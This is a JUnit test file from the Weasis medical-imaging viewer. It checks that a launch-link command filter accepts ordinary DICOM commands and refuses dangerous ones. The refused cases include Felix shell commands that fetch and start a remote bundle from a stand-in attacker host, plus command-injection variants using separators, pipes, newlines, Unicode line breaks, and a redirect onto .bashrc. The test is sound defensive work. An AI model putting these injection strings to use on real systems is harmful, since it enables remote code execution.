/*
 * Copyright (c) 2026 Weasis Team and other contributors.
 *
 * This program and the accompanying materials are made available under the terms of the Eclipse
 * Public License 2.0 which is available at https://www.eclipse.org/legal/epl-2.0, or the Apache
 * License, Version 2.0 which is available at https://www.apache.org/licenses/LICENSE-2.0.
 *
 * SPDX-License-Identifier: EPL-2.0 OR Apache-2.0
 */
package org.weasis.pref;

import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

class LinkCommandsTest {

  @ParameterizedTest
  @ValueSource(
      strings = {
        "dicom:get -w \"https://pacs.org/manifest?patientID=1&studyUID=1.2.3\"",
        "dicom:rs --url \"https://pacs.org/dicom-web\" -r \"patientID=12;3\" --query-ext \"&a=b\"",
        "dicom:get -l \"C:\\Users\\me\\DICOM\"",
        "dicom:get -l /home/me/dicom",
        "dicom:close --all",
        "dicom:rs --url \"https://pacs.org\" -r patientID=1 -r \"studyUID=1.2\"",
        "image:get -f 'https://host.org/a $b.png'",
        "weasis:ui -v",
        "dcmview2d:zoom -s 2.0",
        "acquire:patient -c \"<?xml version='1.0'?><patient/>\"",
        "  dicom:get -w \"https://host/x\"  "
      })
  void acceptsWeasisCommands(String command) {
    assertTrue(LinkCommands.refusal(command, LinkCommands.DEFAULT_SCOPES).isEmpty(), command);
  }

  @ParameterizedTest
  @ValueSource(
      strings = {
        "felix:start http://attacker.lab/evil.jar",
        "felix:bundlelevel -i 1",
        "felix:install http://attacker.lab/evil.jar",
        "gogo:gosh --login",
        "obr:deploy x",
        "config:export /tmp/x",
        "FELIX:start http://attacker.lab/evil.jar",
        "start http://attacker.lab/evil.jar",
        "($.context installBundle http://attacker.lab/evil.jar) start",
        "dicom:get -l x; felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x && felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x & felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x | felix:start http://attacker.lab/evil.jar",
        "dicom:get -l (felix:start http://attacker.lab/evil.jar)",
        "dicom:get -l { felix:start http://attacker.lab/evil.jar }",
        "dicom:get -l $.context",
        "dicom:get -l \"${.context}\"",
        "dicom:get -l x > /home/user/.bashrc",
        "dicom:get -l x\nfelix:start http://attacker.lab/evil.jar",
        "dicom:get -l \"unterminated",
        "dicom:get=x",
        "dicom:get = felix:start http://attacker.lab/evil.jar",
        "dicom:get\t=felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x =felix:start http://attacker.lab/evil.jar",
        "dicom:get\u2028x=felix:start http://attacker.lab/evil.jar",
        "dicom:get\u3000x=felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x\u2028felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x\u0085felix:start http://attacker.lab/evil.jar",
        "dicom:get -l x\n",
        "dicom:get -l x\r\n",
        "",
        "   "
      })
  void refusesShellCommandsAndSyntax(String command) {
    assertFalse(LinkCommands.refusal(command, LinkCommands.DEFAULT_SCOPES).isEmpty(), command);
  }
}
